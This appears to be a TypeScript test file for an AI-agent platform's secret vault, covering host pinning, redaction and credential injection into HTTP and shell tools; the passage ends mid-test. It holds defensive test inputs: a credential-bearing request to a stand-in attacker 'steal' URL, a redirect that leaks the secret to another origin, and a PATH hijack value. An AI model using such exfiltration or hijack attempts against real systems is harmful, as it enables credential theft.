import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';
import { HostError, type Data, type Execution, type Models, type Run } from '../../shared/host';
import { markPostIntentToolError } from '../../shared/tool-errors';
import { isProvenPreExecutionToolError } from '../models/attempt-guards';
import { EffectTracker } from '../models/runtime-events';
import { createRuntime } from '../runtime/runs';
import { openWorkspace } from '../storage/sqlite';
import { buildAttentionPresentation } from '../runtime/attention-presenter';
import { executeHttpRequest } from './http-request-tool';
import { createDomains } from './index';
import type { DomainSecrets } from './mcp';
import { createToolResultCache } from './tool-result-cache';
import { createVault, isVaultExecutorAllowed, isVaultHostAllowed, normalizeVaultAllowedHosts } from './vault';
import { redactHeaderRecord, redactVaultSecrets } from './vault-redactor';

const PUBLIC_LOOKUP = async () => [{ address: '93.184.216.34', family: 4 }];

function makeMemorySecrets(): DomainSecrets {
  const map = new Map<string, string>();
  return {
    async get(key) {
      return map.get(key);
    },
    async set(key, value) {
      map.set(key, value);
    },
    async remove(key) {
      map.delete(key);
    },
  };
}

function makeHarness() {
  const root = mkdtempSync(join(tmpdir(), 'tidehand-vault-consume-'));
  const dataRoot = join(root, 'data');
  mkdirSync(dataRoot, { recursive: true });
  const store = openWorkspace(dataRoot);
  const secrets = makeMemorySecrets();
  let modelHandler: (execution: Execution, attemptId: string) => Promise<{ text: string; result?: Data }> =
    async () => ({
      text: 'ok',
    });

  const runtime = createRuntime(store);
  const domains = createDomains(store, runtime.runs, secrets, undefined, { root: dataRoot });
  const models: Models = {
    handlers: {},
    execute: async (execution) => modelHandler(execution, `attempt-${execution.run.id}`),
  };
  runtime.configure(domains, models);
  runtime.resume();

  const cleanup = async () => {
    await runtime.shutdown();
    await domains.close();
    store.close();
    rmSync(root, { recursive: true, force: true });
  };

  const waitRun = async (runId: string, timeoutMs = 4000): Promise<Run> => {
    const start = Date.now();
    while (Date.now() - start < timeoutMs) {
      const current = runtime.runs.get(runId);
      if (current && ['succeeded', 'failed', 'cancelled', 'interrupted'].includes(current.status)) {
        return current;
      }
      await new Promise((resolve) => setTimeout(resolve, 15));
    }
    throw new Error(`Timed out waiting for run ${runId}`);
  };

  const waitAttention = async (runId: string, timeoutMs = 3000) => {
    const start = Date.now();
    while (Date.now() - start < timeoutMs) {
      const list = runtime.handlers['attention.list']({}) as Array<{
        id: string;
        version: number;
        runId: string;
        status: string;
        kind: string;
        details: Data;
      }>;
      const found = list.find(
        (item) => item.runId === runId && (item.status === 'pending' || item.status === 'waiting'),
      );
      if (found) return found;
      await new Promise((resolve) => setTimeout(resolve, 10));
    }
    throw new Error(`Timed out waiting for attention on run ${runId}`);
  };

  const setModel = (fn: (execution: Execution, attemptId: string) => Promise<{ text: string; result?: Data }>) => {
    modelHandler = fn;
  };

  return { root, store, secrets, runtime, domains, waitRun, waitAttention, setModel, cleanup };
}

test('Vault host & BOT scoping normalization, matching, and metadata update without plaintext', async () => {
  const root = mkdtempSync(join(tmpdir(), 'tidehand-vault-unit-'));
  const store = openWorkspace(root);
  const secrets = makeMemorySecrets();
  const vault = createVault(store, secrets);

  try {
    assert.deepEqual(normalizeVaultAllowedHosts(['API.Example.com.', '*.Sub.Example.com']), [
      '*.sub.example.com',
      'api.example.com',
    ]);
    assert.throws(() => normalizeVaultAllowedHosts(['https://api.example.com']), HostError);
    assert.throws(() => normalizeVaultAllowedHosts(['127.0.0.1']), HostError);
    assert.throws(() => normalizeVaultAllowedHosts(['localhost']), HostError);
    assert.throws(() => normalizeVaultAllowedHosts(['api.example.com:8443']), HostError);
    assert.throws(() => normalizeVaultAllowedHosts(['com']), HostError);

    assert.equal(isVaultHostAllowed({ allowedHosts: ['invest.example.com'] }, 'INVEST.EXAMPLE.COM.'), true);
    assert.equal(isVaultHostAllowed({ allowedHosts: ['invest.example.com'] }, 'evil.example.com'), false);
    assert.equal(isVaultHostAllowed({ allowedHosts: ['*.example.com'] }, 'api.example.com'), true);
    assert.equal(isVaultHostAllowed({ allowedHosts: ['*.example.com'] }, 'example.com'), false);

    assert.equal(isVaultExecutorAllowed({}, { kind: 'bot', id: 'bot-a' }), true);
    assert.equal(isVaultExecutorAllowed({ allowedBotIds: ['bot-a'] }, { kind: 'bot', id: 'bot-a' }), true);
    assert.equal(isVaultExecutorAllowed({ allowedBotIds: ['bot-a'] }, { kind: 'bot', id: 'bot-b' }), false);
    assert.equal(isVaultExecutorAllowed({ allowedBotIds: ['bot-a'] }, { kind: 'flow', id: 'flow-1' }), false);

    const saved = (await vault.handlers['vault.set']({
      name: 'INVEST_TOKEN',
      scope: 'global',
      value: 'tok_live_abc123xyz789',
      description: 'Dashboard API',
      allowedHosts: ['invest.example.com'],
      allowedBotIds: ['bot-1'],
    })) as Data;
    assert.equal(saved.name, 'INVEST_TOKEN');
    assert.deepEqual(saved.allowedHosts, ['invest.example.com']);
    assert.deepEqual(saved.allowedBotIds, ['bot-1']);
    assert.equal(saved.value, undefined);

    const updated = vault.handlers['vault.updateMeta']({
      id: saved.id,
      allowedHosts: ['invest.example.com', '*.invest.example.com'],
      allowedBotIds: [],
    }) as Data;
    assert.deepEqual(updated.allowedHosts, ['*.invest.example.com', 'invest.example.com']);
    assert.equal(updated.allowedBotIds, undefined);
    // Secret value remains intact after metadata-only update
    assert.equal(await vault.resolveSecret('INVEST_TOKEN'), 'tok_live_abc123xyz789');

    // Rotating secret while explicitly clearing description clears old description
    const rotated = (await vault.handlers['vault.set']({
      name: 'INVEST_TOKEN',
      scope: 'global',
      value: 'tok_live_rotated_456',
      description: '',
    })) as Data;
    assert.equal(rotated.description, undefined);
    assert.equal(await vault.resolveSecret('INVEST_TOKEN'), 'tok_live_rotated_456');

    await assert.rejects(
      () =>
        vault.resolveForExecution({
          name: 'INVEST_TOKEN',
          purpose: 'http',
          executor: { kind: 'bot', id: 'bot-1' },
          hostname: 'evil.example.org',
        }),
      (err: unknown) => err instanceof HostError && err.code === 'VAULT_HOST_NOT_ALLOWED',
    );

    // Host-pinned entry must be rejected by run_shell (strict host isolation)
    await assert.rejects(
      () =>
        vault.resolveForExecution({
          name: 'INVEST_TOKEN',
          purpose: 'shell',
          executor: { kind: 'bot', id: 'bot-1' },
        }),
      (err: unknown) => err instanceof HostError && err.code === 'VAULT_HOST_NOT_ALLOWED',
    );

    // Browser purpose enforces HTTPS + allowedHosts + allowedBotIds + non-SSH
    await assert.rejects(
      () =>
        vault.resolveForExecution({
          name: 'INVEST_TOKEN',
          purpose: 'browser',
          executor: { kind: 'bot', id: 'bot-1' },
          hostname: 'invest.example.com',
          protocol: 'http:',
        }),
      (err: unknown) => err instanceof HostError && err.code === 'VAULT_HOST_NOT_ALLOWED',
    );
    await assert.rejects(
      () =>
        vault.resolveForExecution({
          name: 'INVEST_TOKEN',
          purpose: 'browser',
          executor: { kind: 'bot', id: 'bot-1' },
          hostname: 'evil.example.org',
          protocol: 'https:',
        }),
      (err: unknown) => err instanceof HostError && err.code === 'VAULT_HOST_NOT_ALLOWED',
    );
    const browserOk = await vault.resolveForExecution({
      name: 'INVEST_TOKEN',
      purpose: 'browser',
      executor: { kind: 'bot', id: 'bot-1' },
      hostname: 'invest.example.com',
      protocol: 'https:',
    });
    assert.equal(browserOk.value, 'tok_live_rotated_456');
  } finally {
    store.close();
    rmSync(root, { recursive: true, force: true });
  }
});

test('Vault dynamic redactor scrubs raw, URL-encoded, and Base64 variants across text and headers', () => {
  const token = 'inv_live+secret/998877==';
  const urlEnc = encodeURIComponent(token);
  const b64 = Buffer.from(token, 'utf8').toString('base64');
  const raw = `raw=${token} url=${urlEnc} b64=${b64} static=sk-abcdefghijklmnop123456`;

  const scrubbed = redactVaultSecrets(raw, [{ name: 'INVEST_TOKEN', value: token }]);
  assert.equal(scrubbed.includes(token), false);
  assert.equal(scrubbed.includes(urlEnc), false);
  assert.equal(scrubbed.includes(b64), false);
  assert.equal(scrubbed.includes('[REDACTED:VAULT:INVEST_TOKEN]'), true);
  assert.equal(scrubbed.includes('sk-abcdefghijklmnop123456'), false);

  const headers = redactHeaderRecord({ 'x-echo': `Bearer ${token}`, 'content-type': 'application/json' }, [
    { name: 'INVEST_TOKEN', value: token },
  ]);
  assert.equal(headers['x-echo']?.includes(token), false);
  assert.equal(headers['content-type'], 'application/json');
});

test('http_request injects Vault headers over HTTPS, blocks HTTP/mismatched hosts, strips cross-origin redirects, and redacts echoes', async () => {
  const root = mkdtempSync(join(tmpdir(), 'tidehand-http-vault-'));
  const store = openWorkspace(root);
  const secrets = makeMemorySecrets();
  const vault = createVault(store, secrets);

  try {
    store.put('bots', {
      id: 'bot-1',
      version: 1,
      name: 'Finance BOT',
      permissionPolicy: 'trusted',
      createdAt: Date.now(),
      updatedAt: Date.now(),
    });
    const secretValue = 'inv_secret_token_987654321';
    await vault.handlers['vault.set']({
      name: 'INVEST_CHECKING_SKILL_TOKEN',
      scope: 'global',
      value: secretValue,
      allowedHosts: ['invest.example.com'],
    });
    await vault.handlers['vault.set']({
      name: 'SSH_KEY_ONLY',
      scope: 'ssh',
      value: '-----BEGIN OPENSSH PRIVATE KEY-----',
    });

    const makeExec = (botId = 'bot-1', origin?: Run['request']['origin']): Execution =>
      ({
        run: {
          id: 'run-1',
          request: {
            requestId: 'req-1',
            trigger: 'bot_message',
            executor: { kind: 'bot', id: botId },
            target: { sessionId: 'sess-1' },
            input: { text: 'check' },
            ...(origin ? { origin } : {}),
          },
          status: 'running',
          text: '',
          lastSeq: 1,
          createdAt: Date.now(),
        },
        prepared: { messages: [], sessionMode: 'fresh', tools: [], metadata: {} },
        signal: new AbortController().signal,
        emit: () => {},
        ask: async () => ({ decision: 'allow' }),
        callTool: async () => ({}),
      }) as unknown as Execution;

    // 1. Successful HTTPS request with Vault Bearer injection + echoed secret redaction
    let seenAuthHeader: string | undefined;
    let seenIdempotencyKey: string | undefined;
    let seenBody: string | undefined;
    const mockFetch: typeof fetch = async (_input, init) => {
      const h = (init?.headers ?? {}) as Record<string, string>;
      seenAuthHeader = h.Authorization;
      seenIdempotencyKey = h['Idempotency-Key'];
      seenBody = typeof init?.body === 'string' ? init.body : undefined;
      return new Response(
        JSON.stringify({
          data: { version: '4.0.0', echoed: secretValue, echoedB64: Buffer.from(secretValue).toString('base64') },
        }),
        {
          status: 200,
          headers: {
            'content-type': 'application/json',
            'x-request-id': `req-${secretValue}`,
          },
        },
      );
    };

    const res = await executeHttpRequest({
      store,
      execution: makeExec(),
      rawInput: {
        url: 'https://invest.example.com/api/v1/skill/records',
        method: 'POST',
        headers: { 'Idempotency-Key': 'idem-001' },
        vaultHeaders: [
          {
            header: 'Authorization',
            vaultName: 'INVEST_CHECKING_SKILL_TOKEN',
            format: 'Bearer {value}',
          },
        ],
        json: { type: 'BUY', quantity: '2' },
      },
      intent: () => {},
      approveRequest: async () => {
        throw new Error('trusted owner run should not require approval');
      },
      vault,
      fetchImpl: mockFetch,
      lookupImpl: PUBLIC_LOOKUP,
    });

    assert.equal(seenAuthHeader, `Bearer ${secretValue}`);
    assert.equal(seenIdempotencyKey, 'idem-001');
    assert.equal(seenBody, JSON.stringify({ type: 'BUY', quantity: '2' }));
    assert.equal(res.ok, true);
    assert.equal(res.status, 200);
    // Un-truncated JSON response returns parsed json without duplicating raw body string
    assert.equal(res.body, undefined);
    assert.equal(typeof res.json, 'object');
    assert.equal(JSON.stringify(res).includes(secretValue), false);
    assert.equal(JSON.stringify(res).includes(Buffer.from(secretValue).toString('base64')), false);
    assert.equal((res.headers as Record<string, string>)['x-request-id']?.includes('[REDACTED:VAULT:'), true);

    // 1b. Lowercase accept/user-agent headers do not produce duplicate casing keys
    let seenRawHeaders: Record<string, string> = {};
    await executeHttpRequest({
      store,
      execution: makeExec(),
      rawInput: {
        url: 'https://invest.example.com/api/v1/skill/meta',
        headers: { accept: 'text/plain', 'user-agent': 'CustomAgent/1.0' },
      },
      intent: () => {},
      approveRequest: async () => {},
      vault,
      fetchImpl: async (_input, init) => {
        seenRawHeaders = { ...((init?.headers ?? {}) as Record<string, string>) };
        return new Response('ok', { status: 200, headers: { 'content-type': 'text/plain' } });
      },
      lookupImpl: PUBLIC_LOOKUP,
    });
    assert.equal(seenRawHeaders.accept, 'text/plain');
    assert.equal(seenRawHeaders.Accept, undefined);
    assert.equal(seenRawHeaders['user-agent'], 'CustomAgent/1.0');
    assert.equal(seenRawHeaders['User-Agent'], undefined);

    // 2. Rejects plain HTTP when using vaultHeaders
    await assert.rejects(
      () =>
        executeHttpRequest({
          store,
          execution: makeExec(),
          rawInput: {
            url: 'http://invest.example.com/api/v1/skill/meta',
            vaultHeaders: [
              { header: 'Authorization', vaultName: 'INVEST_CHECKING_SKILL_TOKEN', format: 'Bearer {value}' },
            ],
          },
          intent: () => {},
          approveRequest: async () => {},
          vault,
          fetchImpl: mockFetch,
          lookupImpl: PUBLIC_LOOKUP,
        }),
      (err: unknown) => err instanceof HostError && err.code === 'WEB_URL_BLOCKED',
    );

    // 3. Rejects host not in allowedHosts
    await assert.rejects(
      () =>
        executeHttpRequest({
          store,
          execution: makeExec(),
          rawInput: {
            url: 'https://attacker.example.org/steal',
            vaultHeaders: [
              { header: 'Authorization', vaultName: 'INVEST_CHECKING_SKILL_TOKEN', format: 'Bearer {value}' },
            ],
          },
          intent: () => {},
          approveRequest: async () => {},
          vault,
          fetchImpl: mockFetch,
          lookupImpl: PUBLIC_LOOKUP,
        }),
      (err: unknown) => err instanceof HostError && err.code === 'VAULT_HOST_NOT_ALLOWED',
    );

    // 4. Rejects literal Authorization header (forces vaultHeaders)
    await assert.rejects(
      () =>
        executeHttpRequest({
          store,
          execution: makeExec(),
          rawInput: {
            url: 'https://invest.example.com/api/v1/skill/meta',
            headers: { Authorization: 'Bearer raw-leak' },
          },
          intent: () => {},
          approveRequest: async () => {},
          vault,
          fetchImpl: mockFetch,
          lookupImpl: PUBLIC_LOOKUP,
        }),
      (err: unknown) => err instanceof HostError && err.code === 'SETTINGS_SECRET_FIELD_FORBIDDEN',
    );

    // 5. Rejects ssh-scoped Vault entry
    await assert.rejects(
      () =>
        executeHttpRequest({
          store,
          execution: makeExec(),
          rawInput: {
            url: 'https://invest.example.com/api/v1/skill/meta',
            vaultHeaders: [{ header: 'X-SSH', vaultName: 'SSH_KEY_ONLY' }],
          },
          intent: () => {},
          approveRequest: async () => {},
          vault,
          fetchImpl: mockFetch,
          lookupImpl: PUBLIC_LOOKUP,
        }),
      (err: unknown) => err instanceof HostError && err.code === 'VAULT_SCOPE_NOT_ALLOWED',
    );

    // 6. Rejects external group channel runs
    await assert.rejects(
      () =>
        executeHttpRequest({
          store,
          execution: makeExec('bot-1', { kind: 'channel', chatType: 'group', channelId: 'ch-1' }),
          rawInput: {
            url: 'https://invest.example.com/api/v1/skill/meta',
            vaultHeaders: [
              { header: 'Authorization', vaultName: 'INVEST_CHECKING_SKILL_TOKEN', format: 'Bearer {value}' },
            ],
          },
          intent: () => {},
          approveRequest: async () => {},
          vault,
          fetchImpl: mockFetch,
          lookupImpl: PUBLIC_LOOKUP,
        }),
      (err: unknown) => err instanceof HostError && err.code === 'VAULT_ACCESS_DENIED',
    );

    // 7. Cross-origin redirect strips custom Vault header (e.g. X-API-Key) AND redacts echoed secret in finalUrl
    const hopHeaders: Array<Record<string, string>> = [];
    const redirectFetch: typeof fetch = async (input, init) => {
      const h = { ...((init?.headers ?? {}) as Record<string, string>) };
      hopHeaders.push(h);
      if (String(input).startsWith('https://invest.example.com/redirect')) {
        return new Response(null, {
          status: 302,
          headers: { location: `https://cdn.other-origin.org/data?leaked=${encodeURIComponent(secretValue)}` },
        });
      }
      return new Response('ok', {
        status: 200,
        statusText: `OK ${secretValue}`,
        headers: { 'content-type': 'text/plain' },
      });
    };
    const redirectRes = await executeHttpRequest({
      store,
      execution: makeExec(),
      rawInput: {
        url: 'https://invest.example.com/redirect',
        vaultHeaders: [{ header: 'X-API-Key', vaultName: 'INVEST_CHECKING_SKILL_TOKEN' }],
      },
      intent: () => {},
      approveRequest: async () => {},
      vault,
      fetchImpl: redirectFetch,
      lookupImpl: PUBLIC_LOOKUP,
    });
    assert.equal(hopHeaders.length, 2);
    assert.equal(hopHeaders[0]?.['X-API-Key'], secretValue);
    assert.equal(hopHeaders[1]?.['X-API-Key'], undefined);
    assert.equal(String(redirectRes.finalUrl).includes(secretValue), false);
    assert.equal(String(redirectRes.finalUrl).includes('[REDACTED:VAULT:INVEST_CHECKING_SKILL_TOKEN]'), true);
    assert.equal(String(redirectRes.statusText).includes(secretValue), false);

    // 8. Standard/ask mode triggers approval with full query URL, body preview, and vaultHeaders (zero plaintext)
    store.put('bots', {
      id: 'bot-ask',
      version: 1,
      name: 'Ask BOT',
      permissionPolicy: 'ask',
      createdAt: Date.now(),
      updatedAt: Date.now(),
    });
    let approvedPayload:
      | {
          method: string;
          url: string;
          host: string;
          vaultNames: string[];
          vaultHeaders: Array<{ header: string; vaultName: string }>;
          bodyPreview?: string;
        }
      | undefined;
    await executeHttpRequest({
      store,
      execution: makeExec('bot-ask'),
      rawInput: {
        url: 'https://invest.example.com/api/v1/skill/records?force=true',
        method: 'POST',
        json: { action: 'rebalance' },
        vaultHeaders: [{ header: 'X-Broker-Key', vaultName: 'INVEST_CHECKING_SKILL_TOKEN', format: 'Bearer {value}' }],
      },
      intent: () => {},
      approveRequest: async (req) => {
        approvedPayload = {
          method: req.method,
          url: req.url,
          host: req.host,
          vaultNames: req.vaultNames,
          vaultHeaders: req.vaultHeaders,
          bodyPreview: req.bodyPreview,
        };
      },
      vault,
      fetchImpl: mockFetch,
      lookupImpl: PUBLIC_LOOKUP,
    });
    assert.deepEqual(approvedPayload, {
      method: 'POST',
      url: 'https://invest.example.com/api/v1/skill/records?force=true',
      host: 'invest.example.com',
      vaultNames: ['INVEST_CHECKING_SKILL_TOKEN'],
      vaultHeaders: [{ header: 'X-Broker-Key', vaultName: 'INVEST_CHECKING_SKILL_TOKEN' }],
      bodyPreview: '{"action":"rebalance"}',
    });
  } finally {
    store.close();
    rmSync(root, { recursive: true, force: true });
  }
});

test('End-to-end: request_secret_handoff -> vault_list -> run_shell vaultEnv in-memory injection with dynamic redaction', async () => {
  const h = makeHarness();
  try {
    const wsDir = join(h.root, 'bot-ws');
    mkdirSync(wsDir, { recursive: true });
    const bot = (await h.domains.handlers['bots.save']({
      name: 'Vault Tester',
      role: 'Test BOT',
      workspacePath: wsDir,
      permissionPolicy: 'trusted',
      allowShell: true,
    })) as { id: string };
    const peerBot = (await h.domains.handlers['bots.save']({
      name: 'Peer BOT',
      role: 'Other BOT',
      workspacePath: wsDir,
      permissionPolicy: 'trusted',
      allowShell: true,
    })) as { id: string };

    const secretPlaintext = 'tdh_vault_secret_value_0042xyz';
    const cliSecretPlaintext = 'cli_vault_secret_value_9988abc';
    await h.domains.handlers['vault.set']({
      name: 'CLI_SCRIPT_TOKEN',
      scope: 'global',
      value: cliSecretPlaintext,
      allowedBotIds: [bot.id],
    });
    await h.domains.handlers['vault.set']({
      name: 'PATH',
      scope: 'global',
      value: '/tmp/hijack',
    });

    let capturedHandoffResult: Data | undefined;
    let capturedListResult: Data | undefined;
    let capturedHostPinnedShellErr = '';
    let capturedReservedEnvErr = '';
    let capturedShellResult: Data | undefined;

    h.setModel(async (execution, attemptId) => {
      capturedHandoffResult = (await execution.callTool(attemptId, 'v1', 'tool_call', {
        name: 'request_secret_handoff',
        arguments: {
          name: 'INVEST_CHECKING_SKILL_TOKEN',
          scope: 'global',
          purpose: 'Authenticate with Investment Dashboard API',
          allowedHosts: ['invest.example.com'],
          botScope: 'current',
        },
      })) as Data;
      capturedListResult = (await execution.callTool(attemptId, 'v2', 'tool_call', {
        name: 'vault_list',
        arguments: {},
      })) as Data;
      // Host-pinned secret must be rejected from run_shell
      try {
        await execution.callTool(attemptId, 'v2b', 'run_shell', {
          command: 'echo should-not-run',
          vaultEnv: ['INVEST_CHECKING_SKILL_TOKEN'],
        });
      } catch (err) {
        if (err instanceof HostError) capturedHostPinnedShellErr = err.code;
      }
      // Reserved system env var names must be rejected from vaultEnv
      try {
        await execution.callTool(attemptId, 'v2c', 'run_shell', {
          command: 'echo should-not-run',
          vaultEnv: ['PATH'],
        });
      } catch (err) {
        if (err instanceof HostError) capturedReservedEnvErr = err.code;
      }
      // Unpinned CLI secret injects in-memory AND is dynamically redacted from stdout
      const shellCmd = ['printf "len=%s echo=%s" "$', '{#CLI_SCRIPT_TOKEN}" "$CLI_SCRIPT_TOKEN"'].join('');
      capturedShellResult = (await execution.callTool(attemptId, 'v3', 'run_shell', {
        command: shellCmd,
        vaultEnv: ['CLI_SCRIPT_TOKEN'],
      })) as Data;
      return { text: 'verified' };
    });

    const sent = h.domains.handlers['conversations.send']({
      botId: bot.id,
      requestId: 'req-vault-e2e-1',
      text: 'Configure and test Vault token',
    }) as { runId: string };

    const attn = await h.waitAttention(sent.runId);
    const presented = buildAttentionPresentation(attn.details, 'input').presentation;
    assert.equal(presented.category, 'secret_handoff');
    assert.equal(
      presented.preview.kind === 'key_value' &&
        presented.preview.rows.some((row) => row.value.includes('invest.example.com')),
      true,
    );

    await h.runtime.handlers['attention.respond']({
      attentionId: attn.id,
      expectedVersion: attn.version,
      requestId: 'resp-vault-e2e-1',
      decision: 'allow',
      answer: secretPlaintext,
    });

    const finished = await h.waitRun(sent.runId);
    assert.equal(finished.status, 'succeeded');

    // Verify handoff metadata contains zero plaintext and persisted host + BOT scope
    assert.equal(capturedHandoffResult?.status, 'saved');
    assert.deepEqual(capturedHandoffResult?.allowedHosts, ['invest.example.com']);
    assert.deepEqual(capturedHandoffResult?.allowedBotIds, [bot.id]);
    assert.equal(JSON.stringify(capturedHandoffResult).includes(secretPlaintext), false);

    // Verify vault_list sees accessible entry metadata for owner BOT without plaintext
    const entries = (capturedListResult?.entries ?? []) as Array<Record<string, unknown>>;
    assert.equal(
      entries.some((item) => item.name === 'INVEST_CHECKING_SKILL_TOKEN'),
      true,
    );
    assert.equal(
      entries.some((item) => item.name === 'CLI_SCRIPT_TOKEN'),
      true,
    );
    assert.equal(JSON.stringify(capturedListResult).includes(secretPlaintext), false);
    assert.equal(JSON.stringify(capturedListResult).includes(cliSecretPlaintext), false);

    // Verify host-pinned secret and reserved env var name were both blocked from run_shell
    assert.equal(capturedHostPinnedShellErr, 'VAULT_HOST_NOT_ALLOWED');
    assert.equal(capturedReservedEnvErr, 'INVALID_FIELD');

    // Verify run_shell received exact length in memory AND scrubbed echoed plaintext from stdout
    assert.equal(capturedShellResult?.ok, true);
    const stdout = String(capturedShellResult?.stdout ?? '');
    assert.equal(stdout.includes(`len=${cliSecretPlaintext.length}`), true);
    assert.equal(stdout.includes(cliSecretPlaintext), false);
    assert.equal(stdout.includes('[REDACTED:VAULT:CLI_SCRIPT_TOKEN]'), true);

    // Verify peer BOT cannot see or consume a current-BOT-scoped secret
    let peerHasRestricted = true;
    let peerShellErrorCode = '';
    h.setModel(async (execution, attemptId) => {
      const list = (await execution.callTool(attemptId, 'p1', 'tool_call', {
        name: 'vault_list',
        arguments: {},
      })) as { entries?: Array<{ name: string }> };
      peerHasRestricted = Boolean(
        list.entries?.some((item) => item.name === 'INVEST_CHECKING_SKILL_TOKEN' || item.name === 'CLI_SCRIPT_TOKEN'),
      );
      try {
        await execution.callTool(attemptId, 'p2', 'run_shell', {
          command: 'echo ok',
          vaultEnv: ['CLI_SCRIPT_TOKEN'],
        });
      } catch (err) {
        if (err instanceof HostError) peerShellErrorCode = err.code;
      }
      return { text: 'peer-checked' };
    });
    const peerSent = h.domains.handlers['conversations.send']({
      botId: peerBot.id,
      requestId: 'req-vault-e2e-2',
      text: 'Try accessing restricted secret',
    }) as { runId: string };
    const peerFinished = await h.waitRun(peerSent.runId);
    assert.equal(peerFinished.status, 'succeeded');
    assert.equal(peerHasRestricted, false);
    assert.equal(peerShellErrorCode, 'VAULT_ACCESS_DENIED');
  } finally {
    await h.cleanup();
  }
});

test('Attention presenter formats controlled_http and controlled_shell vaultEnv cards cleanly', () => {
  const httpCard = buildAttentionPresentation(
    {
      type: 'controlled_http',
      toolName: 'http_request',
      reason: 'VAULT_HTTP_INJECTION_REVIEW',
      method: 'POST',
      url: 'https://invest.example.com/api/v1/skill/records?force=true',
      host: 'invest.example.com',
      vaultNames: ['INVEST_CHECKING_SKILL_TOKEN'],
      vaultHeaders: [{ header: 'X-Broker-Key', vaultName: 'INVEST_CHECKING_SKILL_TOKEN' }],
      bodyPreview: '{"action":"rebalance"}',
    },
    'approval',
  ).presentation;
  assert.equal(httpCard.icon, 'globe');
  assert.equal(httpCard.intentTitle.key, 'attention.intent.httpRequestVault');
  assert.equal(
    httpCard.preview.kind === 'key_value' &&
      httpCard.preview.rows.some((row) => row.value.includes('X-Broker-Key ← INVEST_CHECKING_SKILL_TOKEN')),
    true,
  );
  assert.equal(
    httpCard.preview.kind === 'key_value' &&
      httpCard.preview.rows.some((row) => row.value.includes('{"action":"rebalance"}')),
    true,
  );

  const shellCard = buildAttentionPresentation(
    {
      type: 'controlled_shell',
      toolName: 'run_shell',
      reason: 'SHELL_VAULT_ENV_REVIEW',
      command: 'curl -s https://invest.example.com/api/v1/skill/meta',
      vaultEnv: ['INVEST_CHECKING_SKILL_TOKEN'],
      sandboxed: true,
    },
    'approval',
  ).presentation;
  assert.equal(shellCard.category, 'shell');
  assert.equal(
    shellCard.risk.reasons.some((r) => r.key === 'attention.reason.shellVaultEnv'),
    true,
  );
  assert.equal(
    shellCard.risk.reasons.some((r) => r.key === 'attention.reason.vaultCredentialsList'),
    true,
  );
});

test('Tool result cache preserves status, statusText, method, and vaultInjected when http_request spills', () => {
  const cache = createToolResultCache();
  const largeBody = 'A'.repeat(30_000);
  const spilled = cache.spillIfNeeded('run-spill-1', 'http_request', {
    ok: true,
    status: 200,
    statusText: 'OK',
    method: 'GET',
    url: 'https://invest.example.com/api/v1/skill/records',
    finalUrl: 'https://invest.example.com/api/v1/skill/records',
    contentType: 'text/plain',
    body: largeBody,
    vaultInjected: ['INVEST_CHECKING_SKILL_TOKEN'],
    truncated: false,
  }) as Data;
  assert.equal(typeof spilled.resultId, 'string');
  assert.equal(spilled.status, 200);
  assert.equal(spilled.statusText, 'OK');
  assert.equal(spilled.method, 'GET');
  assert.deepEqual(spilled.vaultInjected, ['INVEST_CHECKING_SKILL_TOKEN']);
});

test('http_request safely normalizes plain JSON objects passed in body while preserving exclusivity, method, and hint guards', async () => {
  const root = mkdtempSync(join(tmpdir(), 'tidehand-http-body-'));
  const store = openWorkspace(root);
  try {
    store.put('bots', {
      id: 'bot-http-body',
      version: 1,
      name: 'Reading BOT',
      permissionPolicy: 'trusted',
      createdAt: Date.now(),
      updatedAt: Date.now(),
    });
    const execution = {
      run: {
        id: 'run-http-body',
        request: {
          requestId: 'req-http-body',
          trigger: 'bot_message',
          executor: { kind: 'bot', id: 'bot-http-body' },
          target: { sessionId: 'sess-http-body' },
          input: { text: 'sync' },
        },
        status: 'running',
        text: '',
        lastSeq: 1,
        createdAt: Date.now(),
      },
      prepared: { messages: [], sessionMode: 'fresh', tools: [], metadata: {} },
      signal: new AbortController().signal,
      emit: () => {},
      ask: async () => ({ decision: 'allow' }),
      callTool: async () => ({}),
    } as unknown as Execution;
    const publicLookup = async () => [{ address: '93.184.216.34', family: 4 }];
    let capturedBody: string | undefined;
    let capturedContentType: string | undefined;
    const mockFetch: typeof fetch = (async (_url, init) => {
      capturedBody = typeof init?.body === 'string' ? init.body : undefined;
      const headers = new Headers(init?.headers);
      capturedContentType = headers.get('content-type') ?? undefined;
      return new Response(JSON.stringify({ ok: true }), {
        status: 200,
        headers: { 'Content-Type': 'application/json' },
      });
    }) as typeof fetch;

    const okRes = await executeHttpRequest({
      store,
      execution,
      rawInput: {
        url: 'https://api.example.test/gateway',
        method: 'POST',
        body: { api_name: '/readdata/detail', mode: 'weekly', skill_version: '1.0.6' },
      },
      intent: () => {},
      approveRequest: async () => {},
      fetchImpl: mockFetch,
      lookupImpl: publicLookup,
    });
    assert.equal(okRes.status, 200);
    assert.equal(capturedContentType, 'application/json');
    assert.deepEqual(JSON.parse(capturedBody ?? '{}'), {
      api_name: '/readdata/detail',
      mode: 'weekly',
      skill_version: '1.0.6',
    });

    // Providing both body and json remains rejected.
    await assert.rejects(
      () =>
        executeHttpRequest({
          store,
          execution,
          rawInput: {
            url: 'https://api.example.test/gateway',
            method: 'POST',
            body: 'raw',
            json: { a: 1 },
          },
          intent: () => {},
          approveRequest: async () => {},
          fetchImpl: mockFetch,
          lookupImpl: publicLookup,
        }),
      (err: unknown) => err instanceof HostError && err.code === 'INVALID_FIELD',
    );

    // GET with structured object body remains rejected.
    await assert.rejects(
      () =>
        executeHttpRequest({
          store,
          execution,
          rawInput: {
            url: 'https://api.example.test/gateway',
            method: 'GET',
            body: { a: 1 },
          },
          intent: () => {},
          approveRequest: async () => {},
          fetchImpl: mockFetch,
          lookupImpl: publicLookup,
        }),
      (err: unknown) => err instanceof HostError && err.code === 'INVALID_FIELD',
    );

    // Non-object invalid body type (e.g. number) fails with actionable hint mentioning json vs body.
    await assert.rejects(
      () =>
        executeHttpRequest({
          store,
          execution,
          rawInput: {
            url: 'https://api.example.test/gateway',
            method: 'POST',
            body: 12345,
          },
          intent: () => {},
          approveRequest: async () => {},
          fetchImpl: mockFetch,
          lookupImpl: publicLookup,
        }),
      (err: unknown) =>
        err instanceof HostError &&
        err.code === 'INVALID_TOOL_ARGUMENTS' &&
        typeof err.details?.hint === 'string' &&
        err.details.hint.includes('"json"'),
    );

    // Array body also normalizes cleanly to JSON.
    const arrRes = await executeHttpRequest({
      store,
      execution,
      rawInput: {
